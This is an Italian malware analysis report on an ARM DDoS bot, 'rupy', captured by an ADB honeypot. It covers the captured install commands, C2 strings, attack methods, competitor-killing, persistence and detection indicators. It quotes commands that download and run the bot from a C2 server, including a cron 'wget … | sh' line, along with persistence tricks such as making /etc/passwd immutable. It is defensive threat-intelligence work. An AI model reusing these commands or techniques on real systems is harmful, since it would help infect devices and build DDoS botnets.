# 08 — Bot `rupy` (ADB, cattura del 2026-12-09)

Analisi statica del binario ARM. Nessun indirizzo è stato contattato.

File di questa cartella: [adb_rupy_install.txt](adb_rupy_install.txt) (comandi ricevuti), [decompiled/](decompiled/rupy_arm_a49e3a7b.c) (Ghidra, 510 funzioni), [stringhe/](stringhe/rupy_stringhe.txt).

## 1. Cattura

`77.239.124[.]18` si collega alla porta ADB dell'honeypot il `2026-12-09` alle `09:14:08 UTC` (utente `root`) ed esegue in sequenza:

| Comando | Scopo |
|---|---|
| `sh -c 'echo zz > /data/local/tmp/z1'` poi `stat -c %s /data/local/tmp/z1` | verifica che si possa scrivere e leggere (test anti-honeypot) |
| `which base64` | verifica gli strumenti disponibili |
| `getprop ro.product.cpu.abi; getprop ro.product.model; getprop ro.build.version.release` | architettura, modello, versione Android |
| `cd /data/local/tmp; busybox wget -q -O rupybin <url> \|\| wget -q -O rupybin <url> \|\| …` | scarica il bot come `rupybin` (cinque varianti: `busybox`, `wget`, `toybox`, con indirizzo IP e con il nome `77-239-124-172.sslip.io`) |

`<url>` = `hxxp://77.239.124[.]172:8732/k9m2x7q4/w3e8r1t6v5/a7s2d9f4g1/d5s2x9`. Il percorso è composto da tre segmenti casuali, probabile protezione contro la scansione del server. Il comando è registrato troncato dopo `SZ=$(s`: la parte finale (verifica della dimensione ed esecuzione) non è disponibile.

## 2. Il file

| | |
|---|---|
| Nome sul server | `d5s2x9` |
| SHA-256 | `a49e3a7b94323e418260fb6f93fa0cffc4689ab7c928fc9d8f70f42a20f9d8a0` |
| Dimensione | 167860 byte |
| Formato | ELF 32 bit ARM EABI5, static-pie, con simboli (`GNU C17 11.2.1`, `-march=armv5t`) |

## 3. Protocollo C2 (testo in chiaro)

Indirizzo e porta sono nel binario: **`77.239.124[.]172`** e **`8732`**. Messaggi trovati:

| Stringa | Uso |
|---|---|
| `BOT %s` | presumibilmente la presentazione; vicino a essa il binario compone un identificativo da un indirizzo MAC (`eth0`, `wlan0`) |
| `[BOT] connected`, `[BOT] delay %ds` | messaggi di stato della connessione |
| `PING` | controllo di vita |
| `STATS\|%d\|%d\|%llu\|%llu\|%s\n` | statistiche periodiche (thread `stats_thread`) |
| `attack` | comando di attacco; il registro interno scrive `[ATK] %s %s:%d for %ds` (metodo, bersaglio, porta, durata) |

Il formato completo del comando `attack` non è stato ricostruito.

## 4. Metodi di attacco

Nomi trovati nel binario: `ntp`, `tls`, `tlsplus`, `tlsplusbypass`, `priv7`, `http-max`/`httpmax`, `https-ai`, `udpspoof`, `udp`, `udpraw`, `pps`, `ppsraw`, `std`, `hex`, `udp-game`, `tcp`, `tcp-home`, `home-hold`, `mix`, `fivem`, `ovh`, `ping`. Funzioni di lavoro: `udp_worker`, `tcp_worker`, `l7_worker`, `ping_worker`, `build_clienthello` (messaggio TLS ClientHello costruito a mano).

Le richieste HTTP usano `User-Agent` variabili e `Referer` casuali (`google.com`, `bing.com`, `facebook.com`, `reddit.com`, `t.co`); la variante `fivem` usa `User-Agent: CitizenFX/1.0`.

Nel binario c'è anche un elenco di indirizzi (nell'ordine in cui compaiono): sette server di tempo del NIST (`132.163.4.101`–`103`, `128.138.140.44`, `129.6.15.28`–`30`), tre altri indirizzi (`98.175.203[.]200`, `162.159.200[.]123`, `185.33.240[.]170`) e cinque indirizzi con porta `8080` (`45.76.112[.]74`, `138.68.60[.]15`, `159.89.112[.]234`, `165.227.140[.]161`, `51.79.179[.]125`). Il ruolo non è stato verificato: l'ordine e la presenza del metodo `ntp` fanno pensare a un elenco di server NTP, e a una lista di proxy per le richieste `CONNECT %s:%d`. Non sono inclusi nei feed IOC perché potrebbero essere servizi legittimi.

## 5. Eliminazione dei concorrenti (`killer`)

- termina i processi il cui nome o percorso richiama `kaiten`, `gafgyt`, `mirai`, `meerkat`, `qbot`, `bashlite`, `tsunami`, `remaiten`, `sora`, `hajime` e altri (`/tmp/kaiten`, `/tmp/gafgyt`, `/var/tmp/meerkat`, `/dev/shm/mirai`, …);
- termina chi ascolta su porte sospette (`netstat -tulpn`);
- cancella le tracce dei concorrenti: voci di crontab con quei nomi, `/etc/cron.d/meerkat`, `/etc/cron.d/mirai`, `/etc/init.d/{meerkat,mirai,kaiten}`, i servizi systemd corrispondenti, e anche **tutto** `/etc/cron.d/*`, `/etc/crontab`, `/var/spool/cron/*` e `crontab -r`.

## 6. Persistenza e protezione

| Meccanismo | Dettaglio |
|---|---|
| Copie nascoste | `/usr/bin/.systemd-update`, `/lib/.udev`, `/boot/.init`, `/usr/local/bin/.sysupd` |
| Cron | riga `@reboot <percorso>` e, ogni 30 minuti, `wget -q -O- http://<indirizzo>:<porta>/bins.sh \| sh` (le due `%s` sono l'indirizzo e la porta del C2) |
| Avvio | `/etc/rc.local` (riga prima di `exit 0`), `/etc/profile`, `/etc/init.d/rupy`, `/etc/systemd/system/rupy.service` |
| Watchdog | `watchdog_thread` e `pgrep -f sysupd \|\| /usr/local/bin/.sysupd &` |
| Protezione | `/tmp/.system-lock`, `chattr +i` su `/tmp/.system-lock/.locked`, **`/etc/passwd` e `/etc/shadow`** (impedisce di cambiare le password) |
| Mimetismo | nome processo `[kworker/0:0]` e `sshd:` |

## 7. Rilevamento

| Dove | Cosa cercare |
|---|---|
| Rete (ingresso) | sessione ADB con `echo zz > /data/local/tmp/z1`, poi `stat`, `which base64` e `getprop` |
| Rete (uscita) | `hxxp://77.239.124[.]172:8732/…` e `77-239-124-172.sslip[.]io` |
| Host | `/usr/local/bin/.sysupd`, `/etc/init.d/rupy`, `rupy.service`, `/tmp/.system-lock`, flag `i` su `/etc/passwd` (`lsattr`) |
| File | regola `Rupy_Bot_ARM` in [`yara/poseidon_spider_rupy_ldcfg.yar`](../../../../yara/poseidon_spider_rupy_ldcfg.yar) |

## 8. Indicatori

| Tipo | Valore | Ruolo |
|---|---|---|
| IPv4 | `77.239.124[.]18` | sorgente ADB |
| IPv4 | `77.239.124[.]172:8732` | staging e C2 |
| Dominio | `77-239-124-172.sslip[.]io` | alias del C2 |
| Percorso | `/k9m2x7q4/w3e8r1t6v5/a7s2d9f4g1/d5s2x9` | file del bot |

Lo stesso `/24` (`77.239.124[.]0/24`) ospita `77.239.124[.]166`, il C2 documentato in [`02_Mirai_HTTP_Stager`](../../../Mirai/Bot_DDoS/02_Mirai_HTTP_Stager). Non è dimostrato che sia lo stesso operatore.

## 9. Limiti

- Il binario non è stato eseguito; protocollo e metodi derivano da stringhe e simboli.
- Il formato di `attack` e la logica di `tlsplus`, `priv7`, `https-ai` non sono stati ricostruiti.
- La parte finale del comando di installazione non è registrata.
